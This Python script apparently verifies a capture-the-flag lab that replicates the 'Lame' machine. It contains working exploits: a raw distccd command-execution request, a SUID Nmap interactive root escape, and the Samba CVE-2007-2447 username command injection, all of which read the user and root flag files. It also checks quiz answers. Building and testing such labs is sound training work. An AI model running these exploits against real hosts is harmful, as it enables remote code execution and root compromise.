#!/usr/bin/env python3
"""External player-path E2E verification for HTB Lame (real upstream Samba 3.0.20 CVE-2007-2447)."""

import ftplib
import json
import os
import re
import socket
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT_DIR = Path(__file__).resolve().parents[3]
MANIFEST_PATH = ROOT_DIR / "labs" / "lame" / "flags" / "manifest.json"
CHALLENGE_PATH = ROOT_DIR / "challenges" / "lame" / "Lame FTP 与 SMB 服务漏洞.md"

TARGET_HOST = os.environ.get("LAME_HOST", "127.0.0.1")
FTP_PORT = int(os.environ.get("LAME_FTP_PORT", "21"))
SSH_PORT = int(os.environ.get("LAME_SSH_PORT", "22"))
SMB139_PORT = int(os.environ.get("LAME_SMB139_PORT", "139"))
SMB_PORT = int(os.environ.get("LAME_SMB_PORT", "445"))

DISTCC_PORT = int(os.environ.get("LAME_DISTCC_PORT", "3632"))


def distcc_exec(command: str) -> str:
    command_arg = f"sh -c '({command})'".encode("ascii")
    request = b"".join([
        b"DIST00000001",
        b"ARGC00000008",
        b"ARGV00000002sh",
        b"ARGV00000002-c",
        f"ARGV{len(command_arg):08x}".encode("ascii"),
        command_arg,
        b"ARGV00000001#",
        b"ARGV00000002-c",
        b"ARGV00000006main.c",
        b"ARGV00000002-o",
        b"ARGV00000006main.o",
        b"DOTI00000001A\n",
    ])
    response = bytearray()
    with socket.create_connection((TARGET_HOST, DISTCC_PORT), timeout=10) as sock:
        sock.settimeout(10)
        sock.sendall(request)
        while b"DOTO00000000" not in response:
            chunk = sock.recv(4096)
            if not chunk:
                break
            response.extend(chunk)
    matches = list(re.finditer(rb"SOUT([0-9a-fA-F]{8})", response))
    assert matches, f"DistCC response missing stdout: {bytes(response)!r}"
    chunks = []
    for match in matches:
        start = match.end()
        length = int(match.group(1), 16)
        chunks.append(bytes(response[start:start + length]))
    return b"".join(chunks).decode("utf-8", errors="replace")


def check_distcc(flags: dict[str, str]) -> None:
    output = distcc_exec("id; cat /home/makis/user.txt; stat -c '%u:%g:%a' /usr/local/nmap/bin/nmap; /usr/local/nmap/bin/nmap --version")
    assert "uid=1(daemon)" in output, f"DistCC did not execute as daemon: {output!r}"
    assert flags["user"] in output, f"DistCC User Flag missing: {output!r}"
    assert "0:0:4755" in output, f"Original Nmap SUID root mode is missing: {output!r}"
    assert "Nmap version 4.53" in output, f"Expected original Nmap 4.53 binary: {output!r}"

    root_output = distcc_exec(
        'printf "\\041id\\n\\041cat /root/root.txt\\nq\\n" | /usr/local/nmap/bin/nmap --interactive'
    )
    assert "euid=0(root)" in root_output, f"Nmap SUID interactive escape did not retain effective root: {root_output!r}"
    assert flags["root"] in root_output, f"Nmap SUID path did not retrieve Root Flag: {root_output!r}"
    print("[PASS] DistCC daemon foothold -> Nmap 4.53 SUID interactive root; User and Root Flags retrieved")


def check_manifest_and_challenge() -> dict[str, str]:
    manifest = json.loads(MANIFEST_PATH.read_text(encoding="utf-8"))
    flags = {item["id"]: item["value"] for item in manifest["flags"]}
    assert "user" in flags and "root" in flags

    md = CHALLENGE_PATH.read_text(encoding="utf-8")
    assert f'answer: "{flags["user"]}"' in md
    assert f'answer: "{flags["root"]}"' in md
    for answer in ('answer: "tmp"', 'answer: "3.0.20"', 'answer: "distccd"', 'answer: "4.53"'):
        assert answer in md, f"Challenge Quiz answer missing: {answer}"
    assert md.count("kind: flag") == 2
    assert "/home/makis/user.txt" not in md
    print("[PASS] Manifest and Challenge quiz answers are synchronized")
    return flags


def check_ftp() -> None:
    ftp = ftplib.FTP()
    ftp.connect(TARGET_HOST, FTP_PORT, timeout=10)
    banner = ftp.getwelcome()
    assert "220" in banner and "vsFTPd 2.3.4" in banner, f"Unexpected FTP banner: {banner}"
    resp = ftp.login("anonymous", "test@example.com")
    assert "230" in resp, f"Expected anonymous FTP allowed (230), got: {resp}"
    entries = ftp.nlst()
    assert entries == [], f"Expected empty FTP directory, got: {entries}"
    ftp.quit()
    print("[PASS] FTP anonymous login allowed (empty dir, vsFTPd 2.3.4 rabbit hole)")


def check_ssh_banner() -> None:
    with socket.create_connection((TARGET_HOST, SSH_PORT), timeout=10) as sock:
        banner = sock.recv(256).decode("utf-8", errors="ignore").strip()
    assert banner.startswith("SSH-2.0-"), f"Unexpected SSH banner: {banner!r}"
    print(f"[PASS] SSH port {SSH_PORT} reachable ({banner})")


def check_smb139() -> None:
    # TCP/139 is the NetBIOS session service used by the original Samba exploit.
    # Share enumeration is performed separately over TCP/445; modern smbclient
    # versions do not reliably negotiate the legacy 139 path with this target.
    with socket.create_connection((TARGET_HOST, SMB139_PORT), timeout=10):
        pass
    print(f"[PASS] SMB/NetBIOS session port {SMB139_PORT} reachable")


def check_smb_shares() -> None:
    out = subprocess.check_output(
        ["smbclient", "-N", "--option=client min protocol=NT1", "-p", str(SMB_PORT), "-L", f"//{TARGET_HOST}"],
        text=True,
        stderr=subprocess.STDOUT,
        timeout=15,
    )
    assert "tmp" in out and "opt" in out and "print$" in out and "3.0.20" in out, (
        f"Unexpected SMB listing: {out}"
    )

    # Verify opt denies anonymous access
    opt_res = subprocess.run(
        ["smbclient", "-N", "--option=client min protocol=NT1", "-p", str(SMB_PORT), f"//{TARGET_HOST}/opt", "-c", "ls"],
        capture_output=True,
        text=True,
        timeout=15,
    )
    assert opt_res.returncode != 0 or "NT_STATUS_ACCESS_DENIED" in (opt_res.stdout + opt_res.stderr), (
        f"opt share should deny anonymous access: {opt_res.stdout} {opt_res.stderr}"
    )

    # Verify tmp allows anonymous write & cleanup
    with tempfile.TemporaryDirectory() as tmpdir:
        test_file = Path(tmpdir) / "lame_e2e_probe.txt"
        test_file.write_text("ok", encoding="utf-8")
        try:
            subprocess.check_call(
                [
                    "smbclient", "-N", "--option=client min protocol=NT1",
                    "-p", str(SMB_PORT), f"//{TARGET_HOST}/tmp",
                    "-c", f"put {test_file} lame_e2e_probe.txt",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=15,
            )
        finally:
            subprocess.run(
                [
                    "smbclient", "-N", "--option=client min protocol=NT1",
                    "-p", str(SMB_PORT), f"//{TARGET_HOST}/tmp",
                    "-c", "del lame_e2e_probe.txt",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=15,
                check=False,
            )
    print("[PASS] SMB 3.0.20 share listing, opt denied, and tmp anonymous RW verified")


def exploit_samba_cve_2007_2447(flags: dict[str, str]) -> None:
    from smb.SMBConnection import SMBConnection

    marker = "lame_samba_e2e_out.txt"
    payload = (
        f"id > /tmp/{marker}; "
        f"cat /home/makis/user.txt >> /tmp/{marker}; "
        f"cat /root/root.txt >> /tmp/{marker}"
    )
    username = f"/=`nohup sh -c '{payload}'`"

    # Use the SMB1 Session Setup implementation from the public PySMB PoC.
    conn = SMBConnection(username, "", "", "")
    try:
        conn.connect(TARGET_HOST, SMB139_PORT, timeout=1)
    except Exception:
        # The vulnerable mapping hook executes before authentication completes.
        pass

    with tempfile.TemporaryDirectory() as tmpdir:
        local_out = Path(tmpdir) / marker
        last_error = ""
        for _ in range(12):
            result = subprocess.run(
                [
                    "smbclient", "-N", "--option=client min protocol=NT1",
                    "-p", str(SMB_PORT), f"//{TARGET_HOST}/tmp",
                    "-c", f"get {marker} {local_out}",
                ],
                capture_output=True,
                text=True,
                timeout=15,
            )
            if result.returncode == 0 and local_out.exists():
                break
            last_error = f"stdout={result.stdout!r} stderr={result.stderr!r}"
            time.sleep(0.5)
        else:
            raise AssertionError(f"CVE-2007-2447 did not create the result file: {last_error}")

        content = local_out.read_text(encoding="utf-8", errors="ignore")
        subprocess.run(
            [
                "smbclient", "-N", "--option=client min protocol=NT1",
                "-p", str(SMB_PORT), f"//{TARGET_HOST}/tmp",
                "-c", f"del {marker}",
            ],
            capture_output=True,
            text=True,
            timeout=15,
            check=False,
        )

    assert "uid=0(root)" in content, f"CVE-2007-2447 did not execute as root: {content!r}"
    assert flags["user"] in content, f"User Flag missing from Samba RCE output: {content!r}"
    assert flags["root"] in content, f"Root Flag missing from Samba RCE output: {content!r}"
    print("[PASS] Samba 3.0.20 CVE-2007-2447 executed as root; User and Root Flags retrieved")


def main() -> int:
    flags = check_manifest_and_challenge()
    check_ftp()
    check_ssh_banner()
    check_smb139()
    check_smb_shares()
    check_distcc(flags)
    exploit_samba_cve_2007_2447(flags)
    print("[SUCCESS] All Lame E2E checks passed!")
    return 0


if __name__ == "__main__":
    sys.exit(main())
